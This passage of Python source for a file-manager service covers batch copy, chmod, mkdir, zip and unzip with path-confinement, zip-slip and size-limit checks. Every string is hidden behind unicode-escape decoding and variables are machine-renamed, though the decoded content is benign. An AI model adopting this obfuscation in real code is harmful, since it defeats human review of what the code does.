                        O0_var_460.append({codecs.decode('\\u0066\\u0072\\u006f\\u006d', 'unicode_escape'): O0_var_461, codecs.decode('\\u0074\\u006f', 'unicode_escape'): O0_var_462, codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064', 'unicode_escape'), codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'): codecs.decode('\\u0064\\u0065\\u0073\\u0074\\u0069\\u006e\\u0061\\u0074\\u0069\\u006f\\u006e\\u0020\\u0069\\u0073\\u0020\\u0069\\u006e\\u0073\\u0069\\u0064\\u0065\\u0020\\u0073\\u006f\\u0075\\u0072\\u0063\\u0065\\u0020\\u0064\\u0069\\u0072\\u0065\\u0063\\u0074\\u006f\\u0072\\u0079', 'unicode_escape')})
                        continue
                    shutil.copytree(str(O0_var_463), str(O0_var_464), symlinks=True)
                O0_var_460.append({codecs.decode('\\u0066\\u0072\\u006f\\u006d', 'unicode_escape'): str(O0_var_463.relative_to(self.O0_fn_110)), codecs.decode('\\u0074\\u006f', 'unicode_escape'): str(O0_var_464.relative_to(self.O0_fn_110)), codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u006f\\u006b', 'unicode_escape')})
                self._audit(codecs.decode('\\u0063\\u006f\\u0070\\u0079\\u005f\\u0062\\u0061\\u0074\\u0063\\u0068', 'unicode_escape'), str(O0_var_461) + codecs.decode('\\u0020\\u002d\\u003e\\u0020', 'unicode_escape') + str(O0_var_462), codecs.decode('\\u006f\\u006b', 'unicode_escape'))
            except HTTPException as e:
                O0_var_460.append({codecs.decode('\\u0066\\u0072\\u006f\\u006d', 'unicode_escape'): O0_var_461, codecs.decode('\\u0074\\u006f', 'unicode_escape'): O0_var_462, codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0064\\u0065\\u006e\\u0069\\u0065\\u0064', 'unicode_escape') if e.status_code == 403 else codecs.decode('\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064', 'unicode_escape'), codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'): codecs.decode('\\u0070\\u0061\\u0074\\u0068\\u0020\\u006f\\u0075\\u0074\\u0073\\u0069\\u0064\\u0065\\u0020\\u0066\\u0069\\u006c\\u0065\\u0020\\u0072\\u006f\\u006f\\u0074', 'unicode_escape') if e.status_code == 403 else str(e.detail)})
            except NotADirectoryError:
                O0_var_460.append({codecs.decode('\\u0066\\u0072\\u006f\\u006d', 'unicode_escape'): O0_var_461, codecs.decode('\\u0074\\u006f', 'unicode_escape'): O0_var_462, codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0064\\u0065\\u006e\\u0069\\u0065\\u0064', 'unicode_escape'), codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'): codecs.decode('\\u0064\\u0065\\u0073\\u0074\\u0069\\u006e\\u0061\\u0074\\u0069\\u006f\\u006e\\u0020\\u0070\\u0061\\u0072\\u0065\\u006e\\u0074\\u0020\\u0069\\u0073\\u0020\\u006e\\u006f\\u0074\\u0020\\u0061\\u0020\\u0064\\u0069\\u0072\\u0065\\u0063\\u0074\\u006f\\u0072\\u0079', 'unicode_escape')})
            except Exception as e:
                O0_var_460.append({codecs.decode('\\u0066\\u0072\\u006f\\u006d', 'unicode_escape'): O0_var_461, codecs.decode('\\u0074\\u006f', 'unicode_escape'): O0_var_462, codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064', 'unicode_escape'), codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'): str(e)})
        O0_var_465 = sum((1 for O0_var_466 in O0_var_460 if O0_var_466[codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape')] == codecs.decode('\\u006f\\u006b', 'unicode_escape')))
        O0_var_467 = len(O0_var_459)
        self._audit(codecs.decode('\\u0063\\u006f\\u0070\\u0079\\u005f\\u0062\\u0061\\u0074\\u0063\\u0068', 'unicode_escape'), str(list(O0_var_459.keys())), codecs.decode('\\u0063\\u006f\\u006d\\u0070\\u006c\\u0065\\u0074\\u0065\\u0064', 'unicode_escape'), {codecs.decode('\\u0074\\u006f\\u0074\\u0061\\u006c', 'unicode_escape'): O0_var_467, codecs.decode('\\u0073\\u0075\\u0063\\u0063\\u0065\\u0073\\u0073', 'unicode_escape'): O0_var_465})
        return _file_batch_result(O0_var_467, O0_var_465, O0_var_460)

    def _parse_mode(self, O0_var_468: str) -> int:
        O0_var_468 = O0_var_468.strip()
        if O0_var_468.isdigit() or (O0_var_468.startswith(codecs.decode('\\u0030', 'unicode_escape')) and O0_var_468[1:].isdigit()):
            return int(O0_var_468, 8)
        if len(O0_var_468) == 9 and all((O0_var_469 in codecs.decode('\\u0072\\u0077\\u0078\\u0053\\u0074\\u0054\\u002d', 'unicode_escape') for O0_var_469 in O0_var_468)):
            O0_var_470 = 0
            O0_var_471 = {codecs.decode('\\u0072', 'unicode_escape'): 4, codecs.decode('\\u0077', 'unicode_escape'): 2, codecs.decode('\\u0078', 'unicode_escape'): 1, codecs.decode('\\u0053', 'unicode_escape'): 0, codecs.decode('\\u0073', 'unicode_escape'): 1, codecs.decode('\\u0054', 'unicode_escape'): 0, codecs.decode('\\u0074', 'unicode_escape'): 1, codecs.decode('\\u002d', 'unicode_escape'): 0}
            for O0_var_472, O0_var_473 in enumerate(O0_var_468):
                if O0_var_473 in O0_var_471:
                    O0_var_474 = 2 - O0_var_472 % 3
                    O0_var_470 |= O0_var_471[O0_var_473] << 6 - O0_var_472 // 3 * 3 + O0_var_474
            return O0_var_470
        if any((O0_var_475 in O0_var_468 for O0_var_475 in [codecs.decode('\\u003d', 'unicode_escape'), codecs.decode('\\u002b', 'unicode_escape'), codecs.decode('\\u002d', 'unicode_escape')])) and any((O0_var_476 in O0_var_468 for O0_var_476 in [codecs.decode('\\u0075', 'unicode_escape'), codecs.decode('\\u0067', 'unicode_escape'), codecs.decode('\\u006f', 'unicode_escape'), codecs.decode('\\u0061', 'unicode_escape')])):
            raise ValueError(codecs.decode('\\u0053\\u0079\\u006d\\u0062\\u006f\\u006c\\u0069\\u0063\\u0020\\u006d\\u006f\\u0064\\u0065\\u0020\\u0027', 'unicode_escape') + str(O0_var_468) + codecs.decode('\\u0027\\u0020\\u006e\\u006f\\u0074\\u0020\\u0066\\u0075\\u006c\\u006c\\u0079\\u0020\\u0073\\u0075\\u0070\\u0070\\u006f\\u0072\\u0074\\u0065\\u0064\\u0020\\u0079\\u0065\\u0074\\u002c\\u0020\\u0075\\u0073\\u0065\\u0020\\u006f\\u0063\\u0074\\u0061\\u006c\\u0020\\u006c\\u0069\\u006b\\u0065\\u0020\\u0027\\u0037\\u0035\\u0035\\u0027', 'unicode_escape'))
        raise ValueError(codecs.decode('\\u0049\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u0020\\u006d\\u006f\\u0064\\u0065\\u0020\\u0066\\u006f\\u0072\\u006d\\u0061\\u0074\\u003a\\u0020\\u0027', 'unicode_escape') + str(O0_var_468) + codecs.decode('\\u0027\\u002e\\u0020\\u0055\\u0073\\u0065\\u0020\\u0027\\u0037\\u0035\\u0035\\u0027\\u002c\\u0020\\u0027\\u0030\\u0036\\u0034\\u0034\\u0027\\u002c\\u0020\\u006f\\u0072\\u0020\\u0027\\u0072\\u0077\\u0078\\u0072\\u002d\\u0078\\u0072\\u002d\\u0078\\u0027', 'unicode_escape'))

    def set_authority(self, O0_var_477: Dict[str, str], recursive: bool=False) -> dict:
        O0_var_478 = []
        for O0_var_479, O0_var_480 in O0_var_477.items():
            try:
                O0_var_481 = self._safe_path(O0_var_479)
                if not O0_var_481.exists():
                    O0_var_478.append({codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape'): O0_var_479, codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'): codecs.decode('\\u004e\\u006f\\u0074\\u0020\\u0066\\u006f\\u0075\\u006e\\u0064', 'unicode_escape')})
                    continue
                O0_var_482 = self._parse_mode(O0_var_480)
                if recursive and O0_var_481.is_dir():
                    for O0_var_483, O0_var_484, O0_var_485 in os.walk(O0_var_481):
                        os.chmod(O0_var_483, O0_var_482)
                        for O0_var_486 in O0_var_484:
                            os.chmod(os.path.join(O0_var_483, O0_var_486), O0_var_482)
                        for O0_var_487 in O0_var_485:
                            os.chmod(os.path.join(O0_var_483, O0_var_487), O0_var_482)
                else:
                    os.chmod(O0_var_481, O0_var_482)
                O0_var_488 = stat.filemode(O0_var_481.stat().st_mode)
                O0_var_478.append({codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape'): str(O0_var_481.relative_to(self.O0_fn_110)), codecs.decode('\\u0072\\u0065\\u0071\\u0075\\u0065\\u0073\\u0074\\u0065\\u0064', 'unicode_escape'): O0_var_480, codecs.decode('\\u0061\\u0070\\u0070\\u006c\\u0069\\u0065\\u0064', 'unicode_escape'): O0_var_488, codecs.decode('\\u006d\\u006f\\u0064\\u0065\\u005f\\u006f\\u0063\\u0074\\u0061\\u006c', 'unicode_escape'): oct(stat.S_IMODE(O0_var_481.stat().st_mode)), codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u006f\\u006b', 'unicode_escape')})
                self._audit(codecs.decode('\\u0063\\u0068\\u006d\\u006f\\u0064', 'unicode_escape'), O0_var_479, codecs.decode('\\u006f\\u006b', 'unicode_escape'), {codecs.decode('\\u006d\\u006f\\u0064\\u0065', 'unicode_escape'): O0_var_480, codecs.decode('\\u0072\\u0065\\u0063\\u0075\\u0072\\u0073\\u0069\\u0076\\u0065', 'unicode_escape'): recursive})
            except HTTPException as e:
                O0_var_478.append({codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape'): O0_var_479, codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'): str(e.detail)})
            except ValueError as e:
                O0_var_478.append({codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape'): O0_var_479, codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'): str(e)})
            except PermissionError:
                O0_var_478.append({codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape'): O0_var_479, codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'): codecs.decode('\\u0050\\u0065\\u0072\\u006d\\u0069\\u0073\\u0073\\u0069\\u006f\\u006e\\u0020\\u0064\\u0065\\u006e\\u0069\\u0065\\u0064', 'unicode_escape')})
            except Exception as e:
                O0_var_478.append({codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape'): O0_var_479, codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'): str(type(e).__name__) + codecs.decode('\\u003a\\u0020', 'unicode_escape') + str(e)})
        O0_var_489 = sum((1 for O0_var_490 in O0_var_478 if O0_var_490[codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape')] == codecs.decode('\\u006f\\u006b', 'unicode_escape')))
        return {codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u006f\\u006b', 'unicode_escape') if O0_var_489 > 0 else codecs.decode('\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064', 'unicode_escape'), codecs.decode('\\u0074\\u006f\\u0074\\u0061\\u006c', 'unicode_escape'): len(O0_var_477), codecs.decode('\\u0073\\u0075\\u0063\\u0063\\u0065\\u0073\\u0073', 'unicode_escape'): O0_var_489, codecs.decode('\\u0072\\u0065\\u0073\\u0075\\u006c\\u0074\\u0073', 'unicode_escape'): O0_var_478}

    def create_directory(self, O0_var_491: str) -> dict:
        O0_var_492 = self._safe_path(O0_var_491)
        if O0_var_492.exists():
            raise HTTPException(409, codecs.decode('\\u0045\\u0078\\u0069\\u0073\\u0074\\u0073\\u003a\\u0020', 'unicode_escape') + str(O0_var_491))
        try:
            self._validate_parent_directory(O0_var_492)
            O0_var_492.mkdir(parents=True)
            self._audit(codecs.decode('\\u006d\\u006b\\u0064\\u0069\\u0072', 'unicode_escape'), str(O0_var_492), codecs.decode('\\u006f\\u006b', 'unicode_escape'))
            return {codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u006f\\u006b', 'unicode_escape'), codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape'): str(O0_var_492.relative_to(self.O0_fn_110))}
        except Exception as e:
            raise FileOperationError(codecs.decode('\\u004d\\u006b\\u0064\\u0069\\u0072\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064\\u003a\\u0020', 'unicode_escape') + str(e), e) from e
    ZIP_MAX_ENTRIES = 20000
    ZIP_MAX_TOTAL_BYTES = 512 * 1024 * 1024
    ZIP_MAX_LISTED_FILES = 500

    def _display_path(self, path: Path) -> str:
        O0_var_493 = path.relative_to(self.O0_fn_110)
        O0_var_494 = str(O0_var_493)
        return O0_var_494 if O0_var_494 else codecs.decode('\\u002e', 'unicode_escape')

    def zip_items(self, O0_var_495: str, O0_var_496: List[str], flat: bool=False) -> dict:
        O0_var_497 = self._safe_path(O0_var_495)
        if O0_var_497.exists() and O0_var_497.is_dir():
            raise HTTPException(400, codecs.decode('\\u0054\\u0061\\u0072\\u0067\\u0065\\u0074\\u0020\\u0069\\u0073\\u0020\\u0061\\u0020\\u0064\\u0069\\u0072\\u0065\\u0063\\u0074\\u006f\\u0072\\u0079\\u003a\\u0020', 'unicode_escape') + str(O0_var_495))
        if not O0_var_496:
            raise HTTPException(400, codecs.decode('\\u0069\\u0074\\u0065\\u006d\\u0073\\u0020\\u0072\\u0065\\u0071\\u0075\\u0069\\u0072\\u0065\\u0064\\u0020\\u0028\\u006e\\u006f\\u006e\\u002d\\u0065\\u006d\\u0070\\u0074\\u0079\\u0020\\u0061\\u0072\\u0072\\u0061\\u0079\\u0029', 'unicode_escape'))
        O0_var_498 = []
        O0_var_499 = 0
        O0_var_500 = False
        try:
            self._validate_parent_directory(O0_var_497)
            O0_var_497.parent.mkdir(parents=True, exist_ok=True)
            if O0_var_497.exists():
                O0_var_497.unlink()
            with zipfile.ZipFile(O0_var_497, codecs.decode('\\u0077', 'unicode_escape'), zipfile.ZIP_DEFLATED) as O0_var_501:
                O0_var_502 = 0

                def add_entry(O0_var_503) -> bool:
                    nonlocal O0_var_502
                    if O0_var_502 >= self.ZIP_MAX_ENTRIES:
                        return False
                    try:
                        O0_var_503()
                    except (FileOperationError, _ZipSourceReadError):
                        raise
                    except Exception as e:
                        raise FileOperationError(codecs.decode('\\u005a\\u0069\\u0070\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064\\u003a\\u0020', 'unicode_escape') + str(e), e) from e
                    O0_var_502 += 1
                    return True

                def add_file(path: Path, O0_var_504: str) -> bool:
                    if O0_var_502 >= self.ZIP_MAX_ENTRIES:
                        return False
                    with path.open(codecs.decode('\\u0072\\u0062', 'unicode_escape')) as O0_var_505:

                        def write_source():
                            with O0_var_501.open(O0_var_504, codecs.decode('\\u0077', 'unicode_escape')) as O0_var_506:
                                while True:
                                    try:
                                        O0_var_507 = O0_var_505.read(1024 * 1024)
                                    except Exception as e:
                                        raise _ZipSourceReadError(str(e)) from e
                                    if not O0_var_507:
                                        break
                                    O0_var_506.write(O0_var_507)
                        return add_entry(write_source)
                for O0_var_508 in O0_var_496:
                    if O0_var_500:
                        O0_var_498.append({codecs.decode('\\u0069\\u0074\\u0065\\u006d', 'unicode_escape'): O0_var_508, codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0073\\u006b\\u0069\\u0070\\u0070\\u0065\\u0064', 'unicode_escape'), codecs.decode('\\u0061\\u0064\\u0064\\u0065\\u0064', 'unicode_escape'): 0})
                        continue
                    try:
                        O0_var_509 = self._safe_path(O0_var_508)
                        if not O0_var_509.exists():
                            O0_var_498.append({codecs.decode('\\u0069\\u0074\\u0065\\u006d', 'unicode_escape'): O0_var_508, codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u006e\\u006f\\u0074\\u005f\\u0066\\u006f\\u0075\\u006e\\u0064', 'unicode_escape'), codecs.decode('\\u0061\\u0064\\u0064\\u0065\\u0064', 'unicode_escape'): 0})
                            continue
                        O0_var_510 = PurePosixPath(O0_var_508.replace(codecs.decode('\\u005c', 'unicode_escape'), codecs.decode('\\u002f', 'unicode_escape')).strip(codecs.decode('\\u002f', 'unicode_escape'))).name or codecs.decode('\\u0069\\u0074\\u0065\\u006d', 'unicode_escape')
                        O0_var_511 = 0
                        if O0_var_509.is_file():
                            if not add_file(O0_var_509, O0_var_510):
                                O0_var_500 = True
                                O0_var_498.append({codecs.decode('\\u0069\\u0074\\u0065\\u006d', 'unicode_escape'): O0_var_508, codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0073\\u006b\\u0069\\u0070\\u0070\\u0065\\u0064', 'unicode_escape'), codecs.decode('\\u0061\\u0064\\u0064\\u0065\\u0064', 'unicode_escape'): 0})
                                continue
                            O0_var_511 = 1
                        elif O0_var_509.is_dir():
                            O0_var_512 = codecs.decode('', 'unicode_escape') if flat else O0_var_510
                            O0_var_513 = False
                            O0_var_514 = sorted(O0_var_509.rglob(codecs.decode('\\u002a', 'unicode_escape')), key=lambda x: len(x.parts))
                            if any((O0_var_515.is_symlink() for O0_var_515 in O0_var_514)):
                                raise OSError(codecs.decode('\\u0073\\u0079\\u006d\\u0062\\u006f\\u006c\\u0069\\u0063\\u0020\\u006c\\u0069\\u006e\\u006b\\u0020\\u006e\\u006f\\u0074\\u0020\\u0073\\u0075\\u0070\\u0070\\u006f\\u0072\\u0074\\u0065\\u0064\\u0020\\u0069\\u006e\\u0020\\u0072\\u0065\\u0063\\u0075\\u0072\\u0073\\u0069\\u0076\\u0065\\u0020\\u007a\\u0069\\u0070', 'unicode_escape'))
                            for O0_var_516 in O0_var_514:
                                O0_var_517 = codecs.decode('\\u002f', 'unicode_escape').join(([O0_var_512] if O0_var_512 else []) + list(O0_var_516.relative_to(O0_var_509).parts))
                                if O0_var_516.is_dir():
                                    if not add_entry(lambda a=O0_var_517: O0_var_501.writestr(zipfile.ZipInfo(a + codecs.decode('\\u002f', 'unicode_escape')), b'')):
                                        O0_var_513 = True
                                        break
                                else:
                                    if not add_file(O0_var_516, O0_var_517):
                                        O0_var_513 = True
                                        break
                                    O0_var_511 += 1
                            if O0_var_513:
                                O0_var_500 = True
                                O0_var_499 += O0_var_511
                                O0_var_498.append({codecs.decode('\\u0069\\u0074\\u0065\\u006d', 'unicode_escape'): O0_var_508, codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0070\\u0061\\u0072\\u0074\\u0069\\u0061\\u006c', 'unicode_escape'), codecs.decode('\\u0061\\u0064\\u0064\\u0065\\u0064', 'unicode_escape'): O0_var_511})
                                continue
                        else:
                            O0_var_498.append({codecs.decode('\\u0069\\u0074\\u0065\\u006d', 'unicode_escape'): O0_var_508, codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), codecs.decode('\\u0061\\u0064\\u0064\\u0065\\u0064', 'unicode_escape'): 0, codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'): codecs.decode('\\u0055\\u006e\\u0073\\u0075\\u0070\\u0070\\u006f\\u0072\\u0074\\u0065\\u0064\\u0020\\u0066\\u0069\\u006c\\u0065\\u0020\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'), codecs.decode('\\u0072\\u0065\\u0061\\u0073\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u0075\\u006e\\u006b\\u006e\\u006f\\u0077\\u006e', 'unicode_escape')})
                            continue
                        O0_var_499 += O0_var_511
                        O0_var_498.append({codecs.decode('\\u0069\\u0074\\u0065\\u006d', 'unicode_escape'): O0_var_508, codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u006f\\u006b', 'unicode_escape'), codecs.decode('\\u0061\\u0064\\u0064\\u0065\\u0064', 'unicode_escape'): O0_var_511})
                        self._audit(codecs.decode('\\u007a\\u0069\\u0070', 'unicode_escape'), O0_var_508, codecs.decode('\\u006f\\u006b', 'unicode_escape'))
                    except FileOperationError:
                        raise
                    except HTTPException as e:
                        O0_var_498.append({codecs.decode('\\u0069\\u0074\\u0065\\u006d', 'unicode_escape'): O0_var_508, codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), codecs.decode('\\u0061\\u0064\\u0064\\u0065\\u0064', 'unicode_escape'): 0, codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'): codecs.decode('\\u0070\\u0061\\u0074\\u0068\\u0020\\u006f\\u0075\\u0074\\u0073\\u0069\\u0064\\u0065\\u0020\\u0066\\u0069\\u006c\\u0065\\u0020\\u0072\\u006f\\u006f\\u0074', 'unicode_escape') if e.status_code == 403 else str(e.detail), codecs.decode('\\u0072\\u0065\\u0061\\u0073\\u006f\\u006e', 'unicode_escape'): _file_error_reason(e)})
                    except Exception as e:
                        O0_var_498.append({codecs.decode('\\u0069\\u0074\\u0065\\u006d', 'unicode_escape'): O0_var_508, codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), codecs.decode('\\u0061\\u0064\\u0064\\u0065\\u0064', 'unicode_escape'): 0, codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'): str(e), codecs.decode('\\u0072\\u0065\\u0061\\u0073\\u006f\\u006e', 'unicode_escape'): _file_error_reason(e)})
            O0_var_518 = O0_var_497.stat().st_size
        except HTTPException:
            raise
        except Exception as e:
            raise FileOperationError(codecs.decode('\\u005a\\u0069\\u0070\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064\\u003a\\u0020', 'unicode_escape') + str(e), e) from e
        O0_var_519 = sum((1 for O0_var_520 in O0_var_498 if O0_var_520[codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape')] == codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape')))
        O0_var_521 = sum((1 for O0_var_522 in O0_var_498 if O0_var_522[codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape')] in (codecs.decode('\\u006f\\u006b', 'unicode_escape'), codecs.decode('\\u0070\\u0061\\u0072\\u0074\\u0069\\u0061\\u006c', 'unicode_escape'))))
        O0_var_523 = codecs.decode('\\u006f\\u006b', 'unicode_escape')
        if O0_var_519:
            O0_var_523 = codecs.decode('\\u0070\\u0061\\u0072\\u0074\\u0069\\u0061\\u006c', 'unicode_escape') if O0_var_521 else codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape')
        response = {codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): O0_var_523, codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape'): self._display_path(O0_var_497), codecs.decode('\\u0065\\u006e\\u0074\\u0072\\u0069\\u0065\\u0073', 'unicode_escape'): O0_var_499, codecs.decode('\\u0073\\u0069\\u007a\\u0065', 'unicode_escape'): O0_var_518, codecs.decode('\\u0072\\u0065\\u0073\\u0075\\u006c\\u0074\\u0073', 'unicode_escape'): O0_var_498}
        if O0_var_519:
            response[codecs.decode('\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065', 'unicode_escape')] = str(O0_var_519) + codecs.decode('\\u0020\\u006f\\u0066\\u0020', 'unicode_escape') + str(len(O0_var_498)) + codecs.decode('\\u0020\\u0069\\u0074\\u0065\\u006d\\u0073\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064', 'unicode_escape')
        return response

    def unzip_archive(self, O0_var_524: str, dest_path: Optional[str]=None, overwrite: bool=True, entries: Optional[List[str]]=None) -> dict:
        O0_var_525 = self._safe_path(O0_var_524)
        if not O0_var_525.exists():
            raise HTTPException(400, codecs.decode('\\u005a\\u0069\\u0070\\u0020\\u006e\\u006f\\u0074\\u0020\\u0066\\u006f\\u0075\\u006e\\u0064\\u003a\\u0020', 'unicode_escape') + str(O0_var_524))
        if O0_var_525.is_dir():
            raise HTTPException(400, codecs.decode('\\u0050\\u0061\\u0074\\u0068\\u0020\\u0069\\u0073\\u0020\\u0061\\u0020\\u0064\\u0069\\u0072\\u0065\\u0063\\u0074\\u006f\\u0072\\u0079\\u003a\\u0020', 'unicode_escape') + str(O0_var_524))
        if dest_path:
            O0_var_526 = self._safe_path(dest_path)
            if O0_var_526.exists() and (not O0_var_526.is_dir()):
                raise HTTPException(400, codecs.decode('\\u0044\\u0065\\u0073\\u0074\\u0069\\u006e\\u0061\\u0074\\u0069\\u006f\\u006e\\u0020\\u0069\\u0073\\u0020\\u0061\\u0020\\u0066\\u0069\\u006c\\u0065\\u003a\\u0020', 'unicode_escape') + str(dest_path))
        else:
            O0_var_526 = O0_var_525.parent
        O0_var_527 = [O0_var_528 for O0_var_528 in entries or [] if O0_var_528] if entries else None
        O0_var_529 = O0_var_526.resolve()
        O0_var_530 = 0
        O0_var_531 = 0
        O0_var_532: List[str] = []
        O0_var_533 = False
        O0_var_534 = 0
        try:
            self._validate_parent_directory(O0_var_526)
            O0_var_526.mkdir(parents=True, exist_ok=True)
            with zipfile.ZipFile(O0_var_525) as O0_var_535:
                for O0_var_536 in O0_var_535.infolist():
                    if O0_var_536.filename.endswith(codecs.decode('\\u002f', 'unicode_escape')):
                        continue
                    if O0_var_530 + O0_var_531 >= self.ZIP_MAX_ENTRIES or O0_var_534 >= self.ZIP_MAX_TOTAL_BYTES:
                        O0_var_531 += 1
                        continue
                    if O0_var_527:
                        O0_var_537 = O0_var_536.filename.replace(codecs.decode('\\u005c', 'unicode_escape'), codecs.decode('\\u002f', 'unicode_escape'))
                        O0_var_538 = O0_var_537.rsplit(codecs.decode('\\u002f', 'unicode_escape'), 1)[-1]
                        if O0_var_537 not in O0_var_527 and O0_var_538 not in O0_var_527:
                            O0_var_531 += 1
                            continue
                    if O0_var_536.flag_bits & 1:
                        O0_var_531 += 1
                        continue
                    O0_var_539 = (O0_var_526 / O0_var_536.filename).resolve()
                    try:
                        O0_var_539.relative_to(O0_var_529)
                    except ValueError:
                        O0_var_531 += 1
                        continue
                    if not overwrite and O0_var_539.exists():
                        O0_var_531 += 1
                        continue
                    if O0_var_534 + O0_var_536.file_size > self.ZIP_MAX_TOTAL_BYTES:
                        O0_var_531 += 1
                        continue
                    O0_var_540 = False
                    try:
                        self._validate_parent_directory(O0_var_539)
                        O0_var_539.parent.mkdir(parents=True, exist_ok=True)
                        with O0_var_535.open(O0_var_536) as O0_var_541:
                            O0_var_542 = open(O0_var_539, codecs.decode('\\u0077\\u0062', 'unicode_escape'))
                            O0_var_540 = True
                            with O0_var_542:
                                O0_var_543 = self.ZIP_MAX_TOTAL_BYTES - O0_var_534
                                O0_var_544 = 0
                                while True:
                                    O0_var_545 = O0_var_541.read(min(1024 * 1024, O0_var_543 + 1))
                                    if not O0_var_545:
                                        break
                                    if len(O0_var_545) > O0_var_543:
                                        raise OSError(codecs.decode('\\u007a\\u0069\\u0070\\u0020\\u0065\\u006e\\u0074\\u0072\\u0079\\u0020\\u0065\\u0078\\u0063\\u0065\\u0065\\u0064\\u0073\\u0020\\u0074\\u006f\\u0074\\u0061\\u006c\\u0020\\u0065\\u0078\\u0074\\u0072\\u0061\\u0063\\u0074\\u0069\\u006f\\u006e\\u0020\\u006c\\u0069\\u006d\\u0069\\u0074', 'unicode_escape'))
                                    O0_var_542.write(O0_var_545)
                                    O0_var_544 += len(O0_var_545)
                                    O0_var_543 -= len(O0_var_545)
                        O0_var_530 += 1
                        O0_var_534 += O0_var_544
                        if len(O0_var_532) < self.ZIP_MAX_LISTED_FILES:
                            O0_var_532.append(self._display_path(O0_var_539))
                        else:
